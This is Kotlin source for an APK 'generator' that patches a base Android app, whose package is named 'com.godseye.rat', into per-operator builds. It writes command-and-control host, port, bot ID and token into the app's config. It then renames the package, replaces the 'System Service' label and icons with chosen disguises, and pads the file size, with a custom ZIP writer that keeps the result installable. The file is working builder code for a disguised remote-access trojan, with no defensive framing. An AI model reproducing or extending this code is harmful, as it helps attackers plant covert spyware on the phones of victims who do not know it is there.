package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.util.zip.CRC32
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val versionName: String = "1.0",
    val versionCode: Int    = 1,
    /** Final APK size target in bytes. 0 = no padding. Padding is added as a
     *  STORED dummy entry INSIDE the zip (appending after EOCD corrupts the APK). */
    val padToBytes: Long    = 0L
)

object ApkPatcher {

    /**
     * Patch [baseApk] per [spec], writing the result to
     * [workDir]/patched.apk. Returns that file.
     *
     * Steps: config.json → C2 config, AndroidManifest.xml → real AXML string
     * pool rebuild (package, label, version — arbitrary lengths),
     * classes*.dex → full package rename via dexlib2, mipmaps → icons.
     * Output zip is written by hand with STORED entries 4-byte aligned
     * (4096 for .so) — Android 11+ requires an aligned resources.arsc.
     */
    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): File {
        val cfg = ("{\"c2_host\":\"${spec.c2Host}\"," +
                "\"c2_port\":${spec.c2Port}," +
                "\"bot_id\":\"${spec.botId}\"," +
                "\"gen_id\":\"${spec.genId}\"," +
                "\"token_hash\":\"${spec.tokenHash}\"," +
                "\"scheme\":\"${spec.scheme}\"," +
                "\"path\":\"/ws\"}").toByteArray(Charsets.UTF_8)

        val manifestRepl = buildList {
            if (spec.pkgName.isNotBlank())
                add(ManifestPatch.Replacement("com.godseye.rat", spec.pkgName))
            if (spec.appLabel.isNotBlank())
                add(ManifestPatch.Replacement("System Service", spec.appLabel))
            if (spec.versionName.isNotBlank() && spec.versionName != "1.0")
                add(ManifestPatch.Replacement("1.0", spec.versionName))
        }

        fun build(padBytes: Long): File {
            val out = File(workDir, "patched.apk").apply { delete() }
            val zb = ZipBuilder(out)
            ZipInputStream(baseApk.inputStream()).use { zin ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    when {
                        name == "assets/config.json" ->
                            data = cfg

                        name == "AndroidManifest.xml" ->
                            data = ManifestPatch.patch(data, manifestRepl)

                        name.startsWith("classes") && name.endsWith(".dex") && spec.pkgName.isNotBlank() ->
                            data = DexRename.rename(data, spec.pkgName)

                        name.endsWith(".png") && spec.iconSet.isNotEmpty() -> {
                            val bucket = spec.iconSet.keys.firstOrNull { name.startsWith(it) }
                            if (bucket != null) data = spec.iconSet[bucket]!!
                        }
                    }

                    zb.add(name, data,
                           stored = (e.method == ZipEntry.STORED),
                           align  = if (name.endsWith(".so")) 4096 else 4)
                    zin.closeEntry()
                    e = zin.nextEntry
                }
            }
            if (padBytes > 0) {
                zb.add(PAD_ENTRY, ByteArray(padBytes.toInt()), stored = true, align = 4)
            }
            zb.finish()
            return out
        }

        var result = build(0)
        if (spec.padToBytes > result.length()) {
            // Two-pass: measure, then compute exact dummy-entry size.
            val padEntryName = PAD_ENTRY.toByteArray(Charsets.UTF_8).size
            val overhead     = 30 + padEntryName + 4
            val padBytes     = spec.padToBytes - result.length() - overhead
            if (padBytes > 0) result = build(padBytes)
        }
        return result
    }

    private const val PAD_ENTRY = "assets/.gepad"
}

/**
 * Minimal hand-rolled ZIP writer with data alignment.
 * ZipOutputStream has no alignment support and loses the offsets AGP
 * originally produced; misaligned resources.arsc breaks Android 11+.
 */
private class ZipBuilder(private val file: File) {

    private data class Cent(
        val name: String, val crc: Long, val compSize: Int, val size: Int,
        val localOffset: Long, val stored: Boolean, val extraLen: Int
    )

    private val fos: OutputStream = FileOutputStream(file)
    private val central = mutableListOf<Cent>()
    private var offset  = 0L
    private var finished = false

    fun add(name: String, data: ByteArray, stored: Boolean, align: Int) {
        check(!finished) { "zip already finished" }
        val nameB = name.toByteArray(Charsets.UTF_8)
        val (comp, compSize) = if (stored) {
            data to data.size
        } else {
            deflate(data)
        }
        val crc = crc32(data)

        // Pad the local extra field so data starts at an aligned file offset.
        val extraLen = ((align - ((offset + 30 + nameB.size) % align)) % align).toInt()

        w32(0x04034b50L); w16(20)
        w16(if (stored) 0 else 0x0800)   // general purpose flag
        w16(if (stored) 0 else 8)        // method: stored / deflate
        w16(DOS_TIME); w16(DOS_DATE)
        w32(crc); w32(compSize.toLong()); w32(data.size.toLong())
        w16(nameB.size); w16(extraLen)
        fos.write(nameB)
        for (i in 0 until extraLen) fos.write(0)
        fos.write(comp)

        central.add(Cent(name, crc, compSize, data.size, offset, stored, extraLen))
        offset += 30L + nameB.size + extraLen + compSize
    }

    fun finish() {
        if (finished) return
        finished = true
        val cdOffset = offset
        val bos = ByteArrayOutputStream2()
        for (c in central) {
            val nameB = c.name.toByteArray(Charsets.UTF_8)
            bos.u32(0x02014b50L); bos.u16(20); bos.u16(20)
            bos.u16(if (c.stored) 0 else 0x0800)
            bos.u16(if (c.stored) 0 else 8)
            bos.u16(DOS_TIME); bos.u16(DOS_DATE)
            bos.u32(c.crc); bos.u32(c.compSize.toLong()); bos.u32(c.size.toLong())
            bos.u16(nameB.size); bos.u16(c.extraLen); bos.u16(0)
            bos.u16(0); bos.u16(0)
            bos.u32(0L); bos.u32(c.localOffset)
            bos.bytes(nameB)
            for (i in 0 until c.extraLen) bos.u8(0)
        }
        val cd = bos.toByteArray()
        fos.write(cd)
        // EOCD
        w32(0x06054b50L); w16(0); w16(0)
        w16(central.size); w16(central.size)
        w32(cd.size.toLong()); w32(cdOffset); w16(0)
        fos.flush(); fos.close()
    }

    private fun deflate(data: ByteArray): Pair<ByteArray, Int> {
        val d = Deflater(Deflater.DEFAULT_COMPRESSION, true)
        d.setInput(data); d.finish()
        val out = ByteArray(data.size + 64)
        val n = d.deflate(out)
        d.end()
        return out.copyOf(n) to n
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32(); c.update(b); return c.value
    }

    private fun w16(v: Int) { fos.write(v and 0xFF); fos.write((v shr 8) and 0xFF) }
    private fun w32(v: Long) {
        fos.write((v and 0xFF).toInt()); fos.write(((v shr 8) and 0xFF).toInt())
        fos.write(((v shr 16) and 0xFF).toInt()); fos.write(((v shr 24) and 0xFF).toInt())
    }

    private class ByteArrayOutputStream2 : OutputStream() {
        private val b = java.io.ByteArrayOutputStream()
        override fun write(v: Int) { b.write(v) }
        fun u8(v: Int) { b.write(v and 0xFF) }
        fun u16(v: Int) { b.write(v and 0xFF); b.write((v shr 8) and 0xFF) }
        fun u32(v: Long) {
            b.write((v and 0xFF).toInt()); b.write(((v shr 8) and 0xFF).toInt())
            b.write(((v shr 16) and 0xFF).toInt()); b.write(((v shr 24) and 0xFF).toInt())
        }
        fun bytes(x: ByteArray) { b.write(x) }
        fun toByteArray(): ByteArray = b.toByteArray()
    }

    companion object {
        // Fixed DOS timestamp (2024-01-01 00:00:00) — keeps builds reproducible.
        private const val DOS_TIME = 0
        private const val DOS_DATE = ((44 shl 9) or (1 shl 5) or 1)  // 2024-01-01
    }
}
